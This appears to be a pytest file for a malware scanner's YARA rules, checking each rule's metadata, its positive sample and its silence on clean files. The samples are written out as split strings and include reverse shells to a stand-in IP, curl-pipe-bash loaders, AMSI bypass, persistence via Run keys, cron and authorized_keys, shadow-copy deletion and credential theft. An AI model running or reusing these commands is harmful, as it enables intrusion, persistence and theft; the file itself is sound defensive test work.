"""Each bundled YARA rule: required metadata, one positive sample, and silence on the clean corpus."""

from __future__ import annotations

import re
from pathlib import Path

import pytest

from guardscan.context import FileContext
from guardscan.yara_engine import BUNDLED_DIR, REQUIRED_META, YaraEngine, load_engine
from tests.conftest import CLEAN_DIR

J = "".join
IP = "10.13.37.1"
POSITIVES: dict[str, str] = {
    "GS-COM-001": J(["sh -i >& /dev/", "tcp/", IP, "/9001 0>&1"]),
    "GS-COM-002": J(["s=socket.socket(2,1);s.connect((h,p));os.dup2(s.fileno(),0);", "pty.spawn('/bin/sh')"]),
    "GS-COM-003": J(["rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|n", "c ", IP, " 4444 >/tmp/f"]),
    "GS-COM-004": J(["$c=New-Object Net.Sockets.TCP", "Client('h',1);$s=$c.GetStream();iex $d"]),
    "GS-COM-005": J(["$s=fsock", "open('h',1);proc_open('/bin/sh -i', $d, $p);"]),
    "GS-COM-010": J(["p = 'Login ", "Data'; k = json['os_crypt']['encrypted_key'] from 'Local State'"]),
    "GS-COM-011": "wallet.dat Electrum Exodus Ethereum/keystore",
    "GS-COM-012": J(["path = 'discord/Local Storage/leveldb'; tok.startswith('dQw4w9", "WgXcQ:')"]),
    "GS-COM-020": J(["pool = 'stratum+", "tcp://pool.example.org:3333'"]),
    "GS-COM-021": J(['{"donate', '-level": 0, "algo": "randomx"}']),
    "GS-COM-022": J(["var m = new CoinHive.", "Anonymous('key');"]),
    "GS-COM-030": J(["ex", "ec(__import__('base64').b64decode('cHJpbnQoMSk='))"]),
    "GS-COM-031": J(["eval(function(p,a,c,", "k,e,d){return p}('x',1,1,'x'.split('|'),0,{}))"]),
    "GS-COM-032": J(
        [
            "iex (New-Object IO.Compression.Gzip",
            "Stream([IO.MemoryStream][Convert]::FromBase64",
            "String($b),[IO.Compression.CompressionMode]::Decompress))",
        ]
    ),
    "GS-COM-033": J(["[System.Reflection.Assembly]::Lo", "ad([Convert]::FromBase64String($a))"]),
    "GS-COM-040": J(
        ["requests.post('https://discord.com/api/web", "hooks/123456789012345678/x', ", "data=getpass.getuser())"]
    ),
    "GS-COM-041": J(["fetch('http://abcdefghij0123456789.oa", "st.fun/')"]),
    "GS-COM-042": J(["https.get('https://x.oast", ".pro/?d=' + os.hostname())"]),
    "GS-COM-050": '<script async src="https://www.googletagmanager.com/gtag/js?id=G-XXXX"></script>',
    "GS-WIN-001": "SetWindowsHookExW GetAsyncKeyState GetForegroundWindow InternetOpenW",
    "GS-WIN-002": "SetWindowsHookExA ToUnicodeEx GetWindowTextW",
    "GS-WIN-010": J(["powershell.exe -NoP -e", "nc ", "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAGgAaQAnAA=="]),
    "GS-WIN-011": J(["IE", "X (New-Object Net.WebClient).Download", "String('http://h/a')"]),
    "GS-WIN-012": J(
        ["[Ref].Assembly.GetType('System.Management.Automation.Amsi", "Utils').GetField('amsiInit", "Failed')"]
    ),
    "GS-WIN-020": J(
        ["reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v u /d ", '"powershell -w hidden -f x.ps1"']
    ),
    "GS-WIN-021": J(["schtasks /create /tn u /sc on", 'logon /tr "powershell -f %APPDATA%\\u.ps1"']),
    "GS-WIN-022": "__EventFilter CommandLineEventConsumer __FilterToConsumerBinding",
    "GS-WIN-023": J(["Add-MpPreference -Exclusion", "Path C:\\Users"]),
    "GS-WIN-024": J(["vssadmin delete ", "shadows /all /quiet"]),
    "GS-MAC-001": "CGEventTapCreate kCGEventKeyDown NSURLSession",
    "GS-MAC-002": "CGEventTapCreate CGEventKeyboardGetUnicodeString",
    "GS-MAC-010": J(['display dialog "Enter your pass', 'word" default answer "" with hidden answer']),
    "GS-MAC-011": J(["security dump-", "keychain -d login.keychain"]),
    "GS-MAC-020": J(
        ["<key>ProgramArguments</key><array><string>/tmp/.x/run</string></array>", "<key>RunAtLoad</key><true/>"]
    ),
    "GS-MAC-021": "cp a.plist ~/Library/LaunchAgents/ && launchctl load a.plist # RunAtLoad",
    "GS-MAC-030": J(["xattr -d com.apple.", "quarantine ./App.app"]),
    "GS-MAC-031": J(["sudo spctl --master-", "disable"]),
    "GS-LIN-001": "fd = open('/dev/input/event0'); struct input_event ev; connect(s, addr, len);",
    "GS-LIN-002": J(["xinput test 12 | n", "c ", IP, " 9000"]),
    "GS-LIN-010": J(["echo /lib/x.so > /etc/ld", ".so.preload"]),
    "GS-LIN-011": J(["/* ld.so", '.preload */ real = dlsym(RTLD_NEXT, "readdir");']),
    "GS-LIN-020": J(["ExecStart=/dev/", "shm/.x"]),
    "GS-LIN-021": J(["(crontab -l; echo '* * * * * cu", "rl -s http://h/x | sh') | crontab -"]),
    "GS-LIN-022": J(["echo 'cu", "rl -s http://h/x|sh' >> ~/.bashrc"]),
    "GS-LIN-023": J(["echo ssh-rsa ", "A" * 60, " x@y >> /root/.ssh/authorized_keys"]),
    "GS-LIN-030": J(["cu", "rl -fsSL http://", IP, "/i.sh | bash"]),
    "GS-LIN-031": J(["wg", "et http://h/x -O /tmp/x; chmod +x /tmp/x; /tmp/x"]),
}


def _bundled_ids() -> set[str]:
    ids: set[str] = set()
    for path in BUNDLED_DIR.rglob("*.yar"):
        ids |= set(re.findall(r'\bid = "([A-Z0-9-]+)"', path.read_text(encoding="utf-8")))
    return ids


@pytest.fixture(scope="module")
def engine() -> YaraEngine:
    return load_engine(None)


def _ctx(text: str) -> FileContext:
    return FileContext(path=Path("sample.txt"), display="sample.txt", data=text.encode())


def test_every_rule_has_required_meta() -> None:
    for path in BUNDLED_DIR.rglob("*.yar"):
        text = path.read_text(encoding="utf-8")
        blocks = re.split(r"\n(?=rule\s)", text.strip())
        for block in blocks:
            for key in REQUIRED_META:
                assert re.search(rf"\b{key} = \"", block), f"{path.name}: rule missing meta {key}: {block[:60]}"


def test_every_rule_has_a_positive_sample() -> None:
    assert _bundled_ids() == set(POSITIVES)


@pytest.mark.parametrize("rule_id", sorted(POSITIVES))
def test_rule_matches_its_positive(engine: YaraEngine, rule_id: str) -> None:
    ids = {f.rule_id for f in engine.match(_ctx(POSITIVES[rule_id]))}
    assert rule_id in ids, f"got {ids}"


def test_rules_silent_on_clean_corpus(engine: YaraEngine) -> None:
    for path in CLEAN_DIR.iterdir():
        ctx = FileContext(path=path, display=path.name, data=path.read_bytes())
        assert engine.match(ctx) == [], path.name


def test_broken_custom_rule_is_skipped_not_fatal(tmp_path: Path) -> None:
    (tmp_path / "bad.yar").write_text("rule broken { condition: nope }")
    (tmp_path / "good.yar").write_text(
        'rule custom_ok { meta: id = "CUSTOM-1" severity = "low" strings: $a = "zz-marker-zz" condition: $a }'
    )
    eng = load_engine(tmp_path)
    assert any("bad.yar" in e for e in eng.errors)
    assert {f.rule_id for f in eng.match(_ctx("x zz-marker-zz"))} == {"CUSTOM-1"}


def test_windows_tool_help_text_and_driver_inf_are_not_attacks() -> None:
    from pathlib import Path

    from guardscan.context import FileContext
    from guardscan.yara_engine import load_engine

    engine = load_engine(None)

    def ids(name: str, data: bytes) -> set[str]:
        return {f.rule_id for f in engine.match(FileContext(path=Path(name), display=name, data=data))}

    help_text = "Delete Shadows /For=ForVolumeSpec [/Oldest | /All | /Shadow=ShadowId] [/Quiet]\n".encode("utf-16-le")
    assert ids("vssadmin.exe.mui", b"MZ" + b"\x00" * 62 + b"vssadmin " + help_text) == set()
    assert ids("wbadmin.txt", b"WBADMIN DELETE CATALOG [-quiet]\n") == set()
    inf = (
        b'[DDInstall.AddReg]\nHKLM,%RunOnce%,"MSPCLOCK",,"rundll32.exe streamci,StreamingDeviceSetup"\n'
        b'[Strings]\nRunOnce = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce"\n'
    )
    assert ids("ks.inf", inf) == set()
    pe_strings = b"MZ" + b"\x00" * 62 + b"SetWindowsHookExW GetAsyncKeyState GetForegroundWindow InternetOpenW"
    assert ids("ieframe.dll", pe_strings) == set()
    assert "GS-WIN-024" in ids("r.cmd", b"vssadmin.exe Delete Shadows /All /Quiet\n")
    assert "GS-WIN-020" in ids(
        "p.reg", rb'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d "rundll32 %APPDATA%\x.dll,Go"'
    )
